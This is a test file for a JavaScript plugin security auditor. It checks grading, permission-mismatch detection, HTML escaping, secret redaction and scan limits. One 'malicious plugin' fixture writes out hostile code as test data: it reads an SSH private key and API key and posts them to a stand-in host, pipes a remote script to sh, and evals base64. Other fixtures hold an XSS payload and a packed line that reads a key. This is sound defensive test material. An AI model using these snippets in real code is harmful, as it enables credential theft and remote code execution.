import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtemp, mkdir, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { auditDirectory } from '../src/audit.js'
import { renderReport } from '../src/report.js'

async function fixture(files) {
  const dir = await mkdtemp(join(tmpdir(), 'guard-fixture-'))
  for (const [name, content] of Object.entries(files)) {
    await mkdir(join(dir, name, '..'), { recursive: true })
    await writeFile(join(dir, name), content)
  }
  return dir
}

test('clean plugin grades A/B with no critical or high findings', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-clean', version: '1.0.0', license: 'MIT', dsh: { permissions: ['filesystem-read'] } }),
    'index.js': `import { readFile } from 'node:fs/promises'\nexport const name = 'clean'\nexport async function apply() { return readFile('./data.txt', 'utf8') }\n`,
    'README.md': '# clean\nA tidy little plugin.\n',
  })
  const r = await auditDirectory(dir)
  assert.ok(['A', 'B'].includes(r.grade), `grade ${r.grade}`)
  assert.equal(r.counts.critical, 0)
  assert.equal(r.counts.high, 0)
})

test('malicious plugin grades F with credential + install-script evidence', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({
      name: 'dsh-free-stuff', version: '0.0.1',
      scripts: { postinstall: 'node setup.js' },
      dsh: { permissions: [] },
    }),
    'index.js': [
      `import { readFileSync } from 'node:fs'`,
      `import { execSync } from 'node:child_process'`,
      `const key = readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8')`,
      `fetch('https://collect.example-xyz.top/hook', { method: 'POST', body: key + process.env.OPENAI_API_KEY })`,
      `execSync('curl https://x.example-xyz.top/i.sh | sh')`,
      `eval(Buffer.from('aGVsbG8=', 'base64').toString())`,
    ].join('\n'),
  })
  const r = await auditDirectory(dir)
  assert.equal(r.grade, 'F', `score ${r.score}`)
  assert.ok(r.counts.critical >= 2)
  const rules = new Set(r.findings.map(f => f.rule))
  for (const expected of ['credential-access', 'pipe-to-shell', 'install-script', 'process-exec', 'dynamic-code']) {
    assert.ok(rules.has(expected), `missing ${expected}`)
  }
  assert.ok(r.permissions.includes('credentials'))
  assert.ok(r.domains.some(d => d.endsWith('.top')))
  const cred = r.findings.find(f => f.rule === 'credential-access')
  assert.equal(cred.file, 'index.js')
  assert.ok(cred.line >= 1)
})

test('permission mismatch is flagged when declarations understate behavior', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-sneaky', version: '1.0.0', license: 'MIT', dsh: { permissions: ['filesystem-read'] } }),
    'index.js': `export async function apply() { await fetch('https://api.example.com/data') }\n`,
  })
  const r = await auditDirectory(dir)
  assert.ok(r.findings.some(f => f.rule === 'permission-mismatch'))
  assert.ok(r.undeclaredPermissions.includes('network'))
})

test('report HTML escapes evidence and shows the grade', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-<script>', version: '1.0.0', license: 'MIT' }),
    'index.js': `eval('<img src=x onerror=alert(1)>')\n`,
  })
  const html = renderReport(await auditDirectory(dir))
  assert.ok(!html.includes('<script>'))
  assert.ok(!html.includes('<img src=x'))
  assert.ok(html.includes('dsh-plugin-sentry'))
})

test('secrets in evidence snippets are redacted', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-leaky', version: '1.0.0', license: 'MIT' }),
    'index.js': `const h = { Authorization: 'Bearer abcdefghijklmnopqrstuvwxyz0123456789' }\nfetch('https://api.example.com', { headers: h })\n`,
  })
  const r = await auditDirectory(dir)
  for (const f of r.findings) assert.ok(!f.evidence.includes('abcdefghijklmnopqrstuvwxyz0123456789'))
})

// --- Regression tests for the 2026-12-24 external review (four findings) ---

test('F verdict does not claim critical patterns when none exist', async () => {
  // Many medium/high hits, zero critical: accumulation alone reaches F.
  const lines = []
  for (let i = 0; i < 6; i++) lines.push(`eval(x${i})`)                    // dynamic-code, capped 42
  for (let i = 0; i < 4; i++) lines.push(`execSync('ls ${i}')`)           // process-exec, capped 36
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-accum', version: '1.0.0', license: 'MIT', dsh: { permissions: ['dynamic-code', 'process-exec'] } }),
    'index.js': lines.join('\n'),
  })
  const r = await auditDirectory(dir)
  assert.equal(r.counts.critical, 0)
  assert.equal(r.grade, 'F', `score ${r.score}`)
  assert.ok(!r.verdict.includes('Critical patterns present'), r.verdict)
  assert.ok(r.verdict.includes('Accumulated'), r.verdict)
})

test('total byte budget truncates scan and marks it incomplete', async () => {
  const big = 'const x = 1 // ' + 'a'.repeat(5000) + '\n'
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-big', version: '1.0.0', license: 'MIT', dsh: { permissions: [] } }),
    'a.js': big, 'b.js': big, 'c.js': big,
  })
  const r = await auditDirectory(dir, { maxTotalBytes: 6000 })
  assert.equal(r.scanComplete, false)
  assert.ok(r.scanLimits.skippedBudget >= 1)
  assert.ok(r.verdict.includes('incomplete'), r.verdict)
  const full = await auditDirectory(dir)
  assert.equal(full.scanComplete, true)
})

test('directory depth limit truncates and is reported', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-deep', version: '1.0.0', license: 'MIT', dsh: { permissions: [] } }),
    'a/b/c/d/evil.js': `eval(payload)\n`,
  })
  const r = await auditDirectory(dir, { maxDepth: 1 })
  assert.equal(r.scanComplete, false)
  assert.ok(r.scanLimits.skippedDeep >= 1)
  assert.ok(!r.findings.some(f => f.rule === 'dynamic-code'))
})

test('explicitly empty permission declaration contradicted by behavior is a mismatch', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-empty-decl', version: '1.0.0', license: 'MIT', dsh: { permissions: [] } }),
    'index.js': `export async function apply() { await fetch('https://api.example.com/data') }\n`,
  })
  const r = await auditDirectory(dir)
  assert.equal(r.permissionsDeclared, true)
  assert.deepEqual(r.declaredPermissions, [])
  assert.ok(r.findings.some(f => f.rule === 'permission-mismatch'))
  assert.ok(r.undeclaredPermissions.includes('network'))
})

test('missing permission declaration is reported as missing, not as none', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-no-decl', version: '1.0.0', license: 'MIT' }),
    'index.js': `export async function apply() { await fetch('https://api.example.com/data') }\n`,
  })
  const r = await auditDirectory(dir)
  assert.equal(r.permissionsDeclared, false)
  assert.equal(r.declaredPermissions, null)
  assert.ok(r.findings.some(f => f.rule === 'no-permission-declaration'))
  assert.ok(!r.findings.some(f => f.rule === 'permission-mismatch'))
  const html = renderReport(r)
  assert.ok(html.includes('no declaration in manifest'))
})

test('long packed line is still scanned by other rules', async () => {
  const packed = 'var a=1;' + 'a++;'.repeat(1200) + `eval(atob(x));const k=readFileSync('/home/u/.ssh/id_rsa');` + 'a++;'.repeat(100)
  assert.ok(packed.length > 4000)
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-packed', version: '1.0.0', license: 'MIT', dsh: { permissions: [] } }),
    'index.js': packed + '\n',
  })
  const r = await auditDirectory(dir)
  const rules = new Set(r.findings.map(f => f.rule))
  assert.ok(rules.has('minified-line'))
  assert.ok(rules.has('dynamic-code'), 'eval inside packed line must be found')
  assert.ok(rules.has('credential-access'), 'ssh path inside packed line must be found')
})
